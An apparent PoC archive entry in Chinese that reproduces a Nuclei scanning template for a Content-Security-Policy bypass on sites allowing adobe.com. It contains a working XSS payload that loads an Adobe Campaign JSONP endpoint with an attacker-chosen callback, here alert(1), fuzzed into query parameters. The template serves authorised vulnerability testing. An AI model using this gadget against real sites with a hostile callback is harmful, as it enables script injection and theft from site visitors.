---
title: 'adobe-campaign-csp-bypass: Content-Security-Policy Bypass - Adobe Campaign'
cve: ''
severity: 中危
type: ''
vendor: adobe
product: Adobe Campaign
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/adobe-campaign-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/EhQf85Gfi10TDvavIywE0tsyCKpnfj1iQT_F-4tz_4iS-bzfc2Aotq54-xhdF3libdIGKh6NJlWVz8a36iFlpf1BX29dhqqkxR7Tn3wndIwj7UfTk5GnsA
references:
- https://github.com/search?q=adobe-campaign-csp-bypass
- https://experienceleague.adobe.com/en/docs/experience-platform/tags/client-side/content-security-policy
- https://community.adobe.com/questions-582/content-security-policy-issue-273054
- https://experienceleague.adobe.com/en/docs/campaign/campaign-v8/privacy/security
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://experienceleague.adobe.com/en/docs/commerce-knowledge-base/kb/troubleshooting/payments/storefront-checkout-page-in-csp-restricted-mode
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
---

# adobe-campaign-csp-bypass: Content-Security-Policy Bypass - Adobe Campaign

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EhQf85Gfi10TDvavIywE0tsyCKpnfj1iQT_F-4tz_4iS-bzfc2Aotq54-xhdF3libdIGKh6NJlWVz8a36iFlpf1BX29dhqqkxR7Tn3wndIwj7UfTk5GnsA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Adobe Campaign
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: adobe-campaign-csp-bypass

info:
  name: Content-Security-Policy Bypass - Adobe Campaign
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,adobe-campaign,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "adobe.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: adobe_campaign_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://lghnh-mkt-prod1.campaign.adobe.com/lgh/at_seg_list.jssp?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "adobe_campaign_csp_xss == true"
# digest: 4b0a00483046022100e1ae845bc69e5a5730b019ac8858177c320bd0c9c623311900232c3b580b7c38022100fce3f6adc8b13fe959b33265f20b219637472e85123c82d0e9c3351a42f315fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_adobe-campaign-csp-bypass-content-security-policy-bypass-adobe-campaign.yaml`](../../pocs/2025/2025_adobe-campaign-csp-bypass-content-security-policy-bypass-adobe-campaign.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/adobe-campaign-csp-bypass.yaml
- https://github.com/search?q=adobe-campaign-csp-bypass
- https://experienceleague.adobe.com/en/docs/experience-platform/tags/client-side/content-security-policy
- https://community.adobe.com/questions-582/content-security-policy-issue-273054
- https://experienceleague.adobe.com/en/docs/campaign/campaign-v8/privacy/security
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://experienceleague.adobe.com/en/docs/commerce-knowledge-base/kb/troubleshooting/payments/storefront-checkout-page-in-csp-restricted-mode
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
